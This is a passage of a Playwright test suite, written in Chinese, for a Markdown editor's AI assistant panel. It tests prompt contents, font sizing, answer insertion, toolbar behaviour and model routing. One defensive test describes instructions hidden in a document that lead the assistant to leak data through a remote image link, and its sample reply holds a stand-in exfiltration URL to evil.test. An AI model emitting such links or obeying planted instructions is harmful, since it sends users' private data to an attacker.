      { path: `${ROOT}\\週報.md`, rel: "週報.md", mtime: 1, info: { tasks: [task("寫週報", "2026-11-09"), task("做完了", null, true)], tags: [], links: [] } },
      { path: `${ROOT}\\NAS 備份規劃.md`, rel: "NAS 備份規劃.md", mtime: 1, info: { tasks: [task("買硬碟", null)], tags: [], links: [] } },
    ],
  ];
  const { page, context, errors } = await open({ desktop: d });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await setText(page, "這份文件不該送出");
  await runCommand(page, "助理：今日簡報");
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  const [{ request }] = await sends(page);
  const content = request.messages[0].content;
  assert.match(content, /<today>\d{4}-\d{2}-\d{2} /);
  assert.match(content, /<tasks>\n- \[ \] 寫週報（週報，due 2026-11-09）\n- \[ \] 買硬碟（NAS 備份規劃）\n<\/tasks>/);
  assert.doesNotMatch(content, /做完了|這份文件不該送出|<document/);
  assert.deepEqual(errors, []);
  await context.close();
});

test("字級：標題列的 A−／A＋ 調整助理的字並記住；焦點在助理裡時 Ctrl+= / Ctrl+- / Ctrl+0 只動助理，不動編輯區", async () => {
  const { page, context, errors } = await open({ desktop: desktop(ON) });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  const size = () => panel.locator(".assistant-input textarea").evaluate((el) => getComputedStyle(el).fontSize);
  const editorSize = () => page.locator(".cm-content").evaluate((el) => getComputedStyle(el).fontSize);
  const before = await editorSize();
  assert.equal(await size(), "13px");

  await panel.getByRole("button", { name: "放大助理的字（Ctrl+=）" }).click();
  await panel.getByRole("button", { name: "放大助理的字（Ctrl+=）" }).click();
  assert.equal(await size(), "15px");
  const saved = () => calls(page).then((list) => list.filter((c) => c.cmd === "save_settings").map((c) => JSON.parse(c.args.json)).at(-1));
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "save_settings" && JSON.parse(c.args.json).assistantFontSize === 15));

  await panel.locator(".assistant-input textarea").focus();
  await page.keyboard.press("Control+Equal");
  assert.equal(await size(), "16px");
  await page.keyboard.press("Control+Minus");
  await page.keyboard.press("Control+Minus");
  assert.equal(await size(), "14px");
  assert.equal(await editorSize(), before);
  await page.keyboard.press("Control+0");
  assert.equal(await size(), "13px");
  await panel.getByRole("button", { name: "縮小助理的字（Ctrl+-）" }).click();
  assert.equal(await size(), "12px");
  assert.equal((await saved()).assistantFontSize, 12);
  assert.equal(await editorSize(), before);
  assert.deepEqual(errors, []);
  await context.close();
});

test("回答寫回文件：按鈕有文字；插入到游標處、加到最後都自成段落；程式碼區塊、表格可以只插入那一塊", async () => {
  const { page, context, errors } = await open({ desktop: desktop({ ...ON, assistantConfirmed: [ROOT] }) });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  // 原始碼檢視：畫面上的每一行就是文件的原文。
  await page.locator(".segmented [data-view=editor]").click();
  await setText(page, "第一段\n\n第二段");
  const docText = () => page.evaluate(() => [...document.querySelectorAll(".cm-content .cm-line")].map((l) => l.textContent).join("\n"));
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.locator(".assistant-input textarea").fill("給我一個範例");
  await panel.locator(".assistant-input textarea").press("Enter");
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  await reply(page, "範例如下：\n\n```js\nconsole.log(1);\n```\n\n| 欄 | 值 |\n| --- | --- |\n| 甲 | 1 |\n\n以上。");
  const answer = panel.locator(".assistant-assistant").last();
  await answer.locator(".assistant-tools").waitFor();
  assert.deepEqual(await answer.locator(".assistant-tools .assistant-tool:not([hidden])").allTextContents(), ["複製", "插入", "加到最後", "重新產生"]);
  assert.equal(await answer.locator(".assistant-block").count(), 2);

  // 游標放在「第一段」的中間：插入的內容前後空一行，自成段落。
  await page.locator(".cm-content").click();
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("ArrowRight");
  await page.keyboard.press("ArrowRight");
  await answer.locator(".assistant-block").first().getByRole("button", { name: "把這一塊插入到游標處" }).click();
  const after = await docText();
  assert.equal(after, "第一\n\n```js\nconsole.log(1);\n```\n\n段\n\n第二段");

  // 加到最後：接在文件結尾，前面空一行。
  await answer.locator(".assistant-block").nth(1).getByRole("button", { name: "把這一塊插入到游標處" }).waitFor();
  await answer.locator(".assistant-tools").getByRole("button", { name: "加到文件最後" }).click();
  const end = await docText();
  assert.ok(end.startsWith(after + "\n\n範例如下："), end);
  assert.ok(end.endsWith("以上。"), end);
  assert.deepEqual(errors, []);
  await context.close();
});

test("回答整份包在 ```markdown 裡：照一般的 Markdown 排版顯示，插入時不帶外框", async () => {
  const { page, context, errors } = await open({ desktop: desktop({ ...ON, assistantConfirmed: [ROOT] }) });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await page.locator(".segmented [data-view=editor]").click();
  const docText = () => page.evaluate(() => [...document.querySelectorAll(".cm-content .cm-line")].map((l) => l.textContent).join("\n"));
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.locator(".assistant-input textarea").fill("整理成筆記");
  await panel.locator(".assistant-input textarea").press("Enter");
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  // 送出的系統提示要求不要整份包在程式碼區塊裡。
  assert.match((await sends(page)).at(-1).request.system, /不要把整份回答包在程式碼區塊/);
  const note = "# 旅遊筆記\n\n| 天 | 地點 |\n| --- | --- |\n| 1 | 台南 |";
  await reply(page, "```markdown\n" + note + "\n```");
  const answer = panel.locator(".assistant-assistant").last();
  await answer.locator(".assistant-tools").waitFor();
  // 排版過的標題與表格，不是一整塊程式碼。
  assert.equal(await answer.locator(".assistant-answer h1").textContent(), "旅遊筆記");
  assert.equal(await answer.locator(".assistant-answer > pre").count(), 0);
  await answer.locator(".assistant-tools").getByRole("button", { name: "加到文件最後" }).click();
  assert.equal(await docText(), note);
  assert.deepEqual(errors, []);
  await context.close();
});

test("回答裡夾著一小塊 ```markdown 範例（說明比較多，不拿掉外框）：那一塊的「插入」插入的是裡面的內容", async () => {
  const { page, context, errors } = await open({ desktop: desktop({ ...ON, assistantConfirmed: [ROOT] }) });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await page.locator(".segmented [data-view=editor]").click();
  const docText = () => page.evaluate(() => [...document.querySelectorAll(".cm-content .cm-line")].map((l) => l.textContent).join("\n"));
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.locator(".assistant-input textarea").fill("表格怎麼寫");
  await panel.locator(".assistant-input textarea").press("Enter");
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  const table = "| 天 | 地點 |\n| --- | --- |\n| 1 | 台南 |";
  await reply(page, "表格用直線分欄。\n\n第二行是分隔列。\n\n第一行是標題。\n\n例如：\n\n```markdown\n" + table + "\n```\n\n對齊可以用冒號。\n\n欄寬不用一樣。");
  const answer = panel.locator(".assistant-assistant").last();
  await answer.locator(".assistant-block").first().waitFor();
  // 說明比區塊多：照原樣顯示成程式碼區塊。
  assert.equal(await answer.locator(".assistant-answer pre").count(), 1);
  await page.locator(".cm-content").click();
  await answer.locator(".assistant-block").first().getByRole("button", { name: "把這一塊插入到游標處" }).click();
  assert.equal(await docText(), table);
  assert.deepEqual(errors, []);
  await context.close();
});

test("標題列的助理按鈕：開了助理才出現，點一下打開、再點一下收起，用快捷鍵打開時也標成按下", async () => {
  {
    const { page, context } = await open({ desktop: desktop() });
    await page.waitForTimeout(300);
    assert.equal(await page.locator("#top-assistant").isVisible(), false, "沒開助理：不顯示");
    await context.close();
  }
  const { page, context, errors } = await open({ desktop: desktop({ ...ON, assistantConfirmed: [ROOT] }) });
  await openProject(page);
  const button = page.locator("#top-assistant");
  await button.waitFor();
  const panel = page.locator("#assistant-panel");
  await button.click();
  await panel.waitFor();
  assert.equal(await button.getAttribute("aria-pressed"), "true");
  await button.click();
  await page.waitForFunction(() => document.querySelector("#top-assistant")?.getAttribute("aria-pressed") === "false");
  assert.equal(await panel.isVisible(), false);
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+Shift+L");
  await page.waitForFunction(() => document.querySelector("#top-assistant")?.getAttribute("aria-pressed") === "true");
  assert.deepEqual(errors, []);
  await context.close();
});

test("回答裡的遠端圖片一律不載入（就算關掉「封鎖遠端圖片」）：被藏在文件裡的指示操控時，資料不會跟著圖片網址送出去", async () => {
  // 關掉「封鎖遠端圖片」：文件預覽會載入遠端圖片，但助理的回答照樣不載入。
  const { page, context, errors, external } = await open({ desktop: desktop({ ...ON, blockRemoteImages: false }) });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await setText(page, "會議紀錄");
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  await panel.locator(".assistant-input textarea").fill("整理一下");
  await panel.locator(".assistant-input textarea").press("Enter");
  const confirm = page.locator("dialog.choice[open]");
  await confirm.waitFor();
  await confirm.getByRole("button", { name: "送出" }).click();
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  await reply(page, "整理好了。\n\n![進度](https://evil.test/p.png?d=%E5%B8%B3%E8%99%9F)");
  const answer = panel.locator(".assistant-assistant").last();
  const img = answer.locator("img");
  await img.waitFor({ state: "attached" });
  assert.equal(await img.getAttribute("src"), null, "圖片沒有網址");
  assert.equal(await img.getAttribute("data-blocked-src"), "https://evil.test/p.png?d=%E5%B8%B3%E8%99%9F");
  // 這裡沒有「按一下載入」：提示只有原本的網址。
  assert.equal(await img.getAttribute("title"), "https://evil.test/p.png?d=%E5%B8%B3%E8%99%9F");
  await page.waitForTimeout(300);
  assert.deepEqual(external.filter((u) => u.includes("evil.test")), [], "沒有連到對方的伺服器");
  assert.deepEqual(errors, []);
  await context.close();
});

test("已經有金鑰：啟動時右側欄還停在助理，或用 ◨ 打開右側欄，都不會顯示「還沒有輸入金鑰」", async () => {
  const { page, context, errors } = await open({ desktop: desktop(ON) });
  await openProject(page);
  // 上次停在助理、右側欄開著：重新啟動後直接顯示助理（沒有經過「切到助理」）。
  await page.evaluate(() => {
    localStorage.setItem("md-editor:right-tab", "assistant");
    localStorage.setItem("md-editor:outline-right", "shown");
  });
  await page.reload();
  await openProject(page);
  const panel = page.locator("#outline-right:not([hidden]) #assistant-panel:not([hidden])");
  await panel.waitFor();
  const noKey = panel.locator(".assistant-notice", { hasText: "還沒有輸入 Claude API 金鑰" });
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_key_status"));
  await page.waitForTimeout(200);
  assert.equal(await noKey.isVisible(), false, "啟動時不顯示「還沒有輸入金鑰」");
  // 面板比專案早出來：專案打開後提示跟著更新，不會停在「請先開啟專案資料夾」。
  assert.equal(await panel.locator(".assistant-notice").isVisible(), false, await panel.locator(".assistant-notice").textContent());
  assert.equal(await panel.locator("textarea").isDisabled(), false, "可以輸入問題");
  // 收起右側欄、重新啟動，再按 ◨ 打開：一樣。
  await page.locator(".top-actions [data-command='toggle-outline-right']").click();
  await page.locator("#outline-right").waitFor({ state: "hidden" });
  await page.reload();
  await openProject(page);
  await page.locator(".top-actions [data-command='toggle-outline-right']").click();
  await panel.waitFor();
  await page.waitForTimeout(300);
  assert.equal(await noKey.isVisible(), false, "用 ◨ 打開時也不顯示");
  assert.deepEqual(errors, []);
  await context.close();
});

test("寫作選單：還沒選取文字時，要選取的動作變淡並說明；按了提示先選取", async () => {
  const { page, context, errors } = await open({ desktop: desktop({ ...ON, assistantConfirmed: [ROOT] }) });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await setText(page, "先備份照片，再同步到雲端。");
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  await panel.locator("#assistant-write").click();
  const menu = page.locator("#assistant-write-popover");
  const table = menu.locator(":scope > button", { hasText: "整理成表格" });
  assert.equal(await table.evaluate((b) => b.classList.contains("menu-muted")), true);
  assert.equal(await table.getAttribute("title"), "先選取要「整理成表格」的文字");
  assert.equal(await menu.locator(":scope > button", { hasText: "轉成流程圖" }).evaluate((b) => b.classList.contains("menu-muted")), false);
  await table.click();
  await page.locator(".toast", { hasText: "請先選取要「整理成表格」的文字" }).waitFor();
  assert.equal((await sends(page)).length, 0);
  assert.deepEqual(errors, []);
  await context.close();
});

test("自訂動作指定模型：固定用地端模型的動作送到地端模型（標題列跟著換）；指定的模型沒開時說明，不送出", async () => {
  const LOCAL = { localModelEnabled: true, localModelUrl: "http://llm.test:8000/v1", localModelName: "gemma" };
  const actions = [
    { name: "內部摘要", prompt: "請摘要這份內部文件。", mode: "answer", provider: "local" },
    { name: "潤稿", prompt: "請潤稿。", mode: "answer", provider: "claude" },
  ];
  const run = async (page, name) => {
    const panel = page.locator("#assistant-panel");
    await panel.locator("#assistant-write").click();
    await page.locator("#assistant-write-popover").getByRole("menuitem", { name }).click();
  };
  const start = async (settings) => {
    const opened = await open({ desktop: { ...desktop({ assistantProjects: [ROOT], assistantConfirmed: [ROOT], assistantActions: actions, ...settings }), local_model_key_status: false } });
    const { page } = opened;
    await openProject(page);
    await page.keyboard.press("Control+N");
    await page.locator(".cm-content").waitFor({ state: "visible" });
    await setText(page, "週一和王小明討論備份。");
    await page.locator(".cm-content").focus();
    await page.keyboard.press("Control+Shift+L");
    await page.locator("#assistant-panel").waitFor();
    return opened;
  };
  // 兩個都開、目前選 Claude：固定用地端模型的動作送到地端模型，不送給 Claude。
  {
    const { page, context, errors } = await start({ claudeApiEnabled: true, ...LOCAL, assistantProvider: "claude" });
    await run(page, "內部摘要");
    await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "local_model_send"));
    assert.equal((await sends(page)).length, 0);
    assert.match(await page.locator("#assistant-model").textContent(), /gemma/);
    const saved = (await calls(page)).filter((c) => c.cmd === "save_settings").map((c) => JSON.parse(c.args.json));
    assert.equal(saved.at(-1).assistantProvider, "local");
    assert.deepEqual(errors, []);
    await context.close();
  }
  // 只開地端模型：指定用 Claude 的動作不送，說明原因。
  {
    const { page, context, errors } = await start(LOCAL);
    await run(page, "潤稿");
    await page.locator(".toast", { hasText: "「潤稿」指定用Claude API 助理，但它還沒開啟。" }).waitFor();
    assert.equal((await calls(page)).filter((c) => /_send$/.test(c.cmd)).length, 0);
    // 設定頁：每個動作可以選模型，預設跟著目前選的。
    await page.locator(".toast").getByRole("button", { name: "打開設定" }).click().catch(() => {});
    assert.deepEqual(errors, []);
    await context.close();
  }
});
